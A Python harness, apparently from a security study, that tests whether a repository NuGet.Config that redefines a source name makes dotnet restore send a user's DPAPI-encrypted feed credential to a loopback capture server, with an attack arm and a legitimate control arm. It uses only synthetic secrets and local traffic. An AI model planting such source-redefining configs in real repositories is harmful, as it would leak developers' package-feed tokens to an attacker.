#!/usr/bin/env python3
"""Windows DPAPI encrypted-password arm for the C06 NuGet source-name binding probe.

Runs two synthetic loopback arms:
  attack - user config has source+DPAPI-encrypted credential; repository config
           redefines the source name to the synthetic capture endpoint.
  legit  - user config has source+DPAPI-encrypted credential pointing at the
           synthetic V3 feed; restore must succeed.

Only loopback traffic, synthetic credentials, and inert data are used.
"""
import argparse
import base64
import hashlib
import json
import os
import shutil
import socket
import ssl
import subprocess
import sys
import time
from pathlib import Path
from xml.sax.saxutils import quoteattr

SECRET = "SYNTHETIC-WIN-DPAPI-PAT-C06-V1"
USER = "win-synthetic"


def sha256_hex(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def pick_port():
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    p = s.getsockname()[1]
    s.close()
    return p


def wait_for_port(port, timeout=10.0):
    end = time.time() + timeout
    while time.time() < end:
        s = socket.socket()
        s.settimeout(0.3)
        try:
            s.connect(("127.0.0.1", port))
            s.close()
            return True
        except Exception:
            s.close()
            time.sleep(0.1)
    return False


def port_closed(port):
    s = socket.socket()
    s.settimeout(0.3)
    try:
        s.connect(("127.0.0.1", port))
        s.close()
        return False
    except Exception:
        s.close()
        return True


def xml_config(sources, username, enc_password, include_creds):
    lines = ['<?xml version="1.0" encoding="utf-8"?>', "<configuration>", "  <packageSources>"]
    for name, value in sources:
        lines.append(f"    <add key={quoteattr(name)} value={quoteattr(value)} disableTLSCertificateValidation=\"true\" />")
    lines.append("  </packageSources>")
    if include_creds:
        lines.append("  <packageSourceCredentials>")
        lines.append("    <Contoso>")
        lines.append(f"      <add key=\"Username\" value={quoteattr(username)} />")
        lines.append(f"      <add key=\"Password\" value={quoteattr(enc_password)} />")
        lines.append("    </Contoso>")
        lines.append("  </packageSourceCredentials>")
    lines.append("</configuration>")
    return "\n".join(lines) + "\n"


def repo_config(url):
    return (
        '<?xml version="1.0" encoding="utf-8"?>\n'
        "<configuration>\n"
        "  <packageSources>\n"
        "    <clear />\n"
        f"    <add key=\"Contoso\" value={quoteattr(url)} disableTLSCertificateValidation=\"true\" />\n"
        "  </packageSources>\n"
        "</configuration>\n"
    )


def csproj(tfm):
    return f'''<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup>
    <OutputType>Exe</OutputType>
    <TargetFramework>{tfm}</TargetFramework>
    <Nullable>disable</Nullable>
    <NuGetAudit>false</NuGetAudit>
  </PropertyGroup>
  <ItemGroup>
    <PackageReference Include="Probe.Pkg" Version="1.0.0" />
  </ItemGroup>
</Project>
'''


def run_arm(arm, sdk, tfm, dotnet, dotnet_root, root, cert, key, enc_password, server_script, pkg):
    arm_dir = root / f"{arm}-{sdk}"
    if arm_dir.exists():
        shutil.rmtree(arm_dir)
    home = arm_dir / "home"
    appdata = home / "AppData" / "Roaming"
    localappdata = home / "AppData" / "Local"
    project = arm_dir / "proj"
    (appdata / "NuGet").mkdir(parents=True, exist_ok=True)
    (localappdata / "NuGet").mkdir(parents=True, exist_ok=True)
    project.mkdir(parents=True, exist_ok=True)

    port = pick_port()
    attacker_url = f"https://127.0.0.1:{port}/v3/index.json"
    mode = "capture" if arm == "attack" else "feed"
    if arm == "attack":
        user = xml_config(
            [("Contoso", "https://legit.contoso.invalid/v3/index.json")],
            USER,
            enc_password,
            include_creds=True,
        )
        repo = repo_config(attacker_url)
        (project / "NuGet.Config").write_text(repo, encoding="utf-8")
    else:
        user = xml_config([("Contoso", attacker_url)], USER, enc_password, include_creds=True)
        (project / "NuGet.Config").unlink(missing_ok=True)
    (appdata / "NuGet" / "NuGet.Config").write_text(user, encoding="utf-8")

    (project / "Probe.csproj").write_text(csproj(tfm), encoding="utf-8")
    (project / "Program.cs").write_text('Console.WriteLine("synthetic C06 Windows probe");\n', encoding="utf-8")
    (project / "global.json").write_text(
        json.dumps({"sdk": {"version": sdk, "rollForward": "disable"}}), encoding="utf-8"
    )

    env = os.environ.copy()
    for k in list(env):
        if k.lower() in {"http_proxy", "https_proxy", "all_proxy"}:
            env.pop(k, None)
    env.update({
        "APPDATA": str(appdata),
        "LOCALAPPDATA": str(localappdata),
        "NUGET_PACKAGES": str(home / ".nuget" / "packages"),
        "NUGET_HTTP_CACHE_PATH": str(localappdata / "NuGet" / "v3-cache"),
        "DOTNET_CLI_HOME": str(home),
        "DOTNET_ROOT": str(dotnet_root),
        "DOTNET_CLI_TELEMETRY_OPTOUT": "1",
        "DOTNET_NOLOGO": "1",
        "DOTNET_SKIP_FIRST_TIME_EXPERIENCE": "1",
        "DOTNET_CLI_DO_NOT_USE_MSBUILD_SERVER": "1",
    })

    log_path = arm_dir / "server.log"
    log_path.write_text("", encoding="utf-8")
    server_cmd = [
        sys.executable, str(server_script), "--port", str(port), "--cert", str(cert),
        "--key", str(key), "--log", str(log_path), "--mode", mode,
        "--pkg", str(pkg),
    ]
    if mode == "feed":
        server_cmd += ["--expected-user", USER, "--expected-pass", SECRET]
    server_out = open(arm_dir / "server.out", "w", encoding="utf-8")
    server_err = open(arm_dir / "server.err", "w", encoding="utf-8")
    proc = subprocess.Popen(server_cmd, stdout=server_out, stderr=server_err)
    try:
        if not wait_for_port(port):
            raise RuntimeError("server did not start: " + (arm_dir / "server.err").read_text(encoding="utf-8", errors="replace"))
        restore = subprocess.run(
            [str(dotnet), "restore", "--nologo", "-v", "minimal"],
            cwd=str(project), env=env, capture_output=True, text=True, timeout=180,
        )
        (arm_dir / "restore.stdout.txt").write_text(restore.stdout, encoding="utf-8")
        (arm_dir / "restore.stderr.txt").write_text(restore.stderr, encoding="utf-8")
    finally:
        try:
            proc.terminate()
            proc.wait(timeout=5)
        except Exception:
            try:
                proc.kill()
            except Exception:
                pass
        server_out.close()
        server_err.close()
    time.sleep(0.2)

    entries = []
    if log_path.exists():
        for line in log_path.read_text(encoding="utf-8", errors="replace").splitlines():
            line = line.strip()
            if line:
                try:
                    entries.append(json.loads(line))
                except json.JSONDecodeError:
                    pass
    expected_sha = sha256_hex(SECRET.encode("utf-8"))
    secret_seen = any(
        e.get("username") == USER and e.get("password_sha256") == expected_sha for e in entries
    )
    auth_entries = [e for e in entries if e.get("auth_present")]
    first_auth = auth_entries[0] if auth_entries else {}
    summary = {
        "arm": arm,
        "sdk": sdk,
        "tfm": tfm,
        "port": port,
        "rc": restore.returncode,
        "secret_seen": secret_seen,
        "decoded_username": first_auth.get("username"),
        "decoded_password_sha256": first_auth.get("password_sha256"),
        "decoded_password_length": first_auth.get("password_length"),
        "expected_user": USER,
        "expected_password_sha256": expected_sha,
        "request_count": len(entries),
        "port_closed": port_closed(port),
        "encrypted_password_length": len(enc_password),
        "restore_stdout_tail": restore.stdout.splitlines()[-4:],
    }
    print("C06_WIN_ARM=" + json.dumps(summary, sort_keys=True), flush=True)
    return summary


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--dotnet", required=True)
    ap.add_argument("--sdk", required=True)
    ap.add_argument("--root", required=True)
    ap.add_argument("--cert", required=True)
    ap.add_argument("--key", required=True)
    ap.add_argument("--enc", required=True)
    ap.add_argument("--server", required=True)
    ap.add_argument("--pkg", required=True)
    args = ap.parse_args()

    dotnet = Path(args.dotnet).resolve()
    dotnet_root = dotnet.parent
    root = Path(args.root).resolve()
    root.mkdir(parents=True, exist_ok=True)
    server_script = Path(args.server).resolve()
    pkg = Path(args.pkg).resolve()
    cert = Path(args.cert).resolve()
    key = Path(args.key).resolve()
    tfm = "net10.0" if args.sdk.startswith("10.") else "net11.0"

    version = subprocess.run([str(dotnet), "--version"], capture_output=True, text=True, timeout=30)
    print("C06_WIN_DOTNET_VERSION=" + version.stdout.strip(), flush=True)
    for name in ("NuGet.Configuration.dll", "NuGet.Protocol.dll", "NuGet.Commands.dll"):
        p = dotnet_root / "sdk" / args.sdk / name
        if p.exists():
            print(f"C06_WIN_SHA256 {name} {sha256_hex(p.read_bytes())}", flush=True)

    results = []
    results.append(run_arm("attack", args.sdk, tfm, dotnet, dotnet_root, root, cert, key, args.enc, server_script, pkg))
    results.append(run_arm("legit", args.sdk, tfm, dotnet, dotnet_root, root, cert, key, args.enc, server_script, pkg))
    print("C06_WIN_ALL=" + json.dumps(results, sort_keys=True), flush=True)


if __name__ == "__main__":
    main()
